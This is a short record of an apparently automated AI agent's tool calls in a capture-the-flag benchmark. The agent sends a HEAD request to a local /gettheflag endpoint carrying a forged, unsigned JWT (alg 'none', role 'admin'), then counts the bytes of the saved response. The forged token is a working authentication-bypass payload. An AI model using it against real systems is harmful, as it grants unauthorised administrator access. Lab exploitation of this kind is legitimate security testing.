# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"head_admin_gettheflag","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"method":"HEAD","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"HEAD /gettheflag（admin token）核验 Content-Length","tool_name":"do_http_request"},{"identifier":"read_saved_response","params":{"command":"wc -c /home/djx/Agent/graduation\\ project/result/yakit-home/xbow104/run_20261205-150646_pid1265925/temp/http-response-596471676.txt","timeout":15},"reason":"统计已保存响应文件字节数","tool_name":"cmd"}],"identifier":"head_and_file_size"}
```

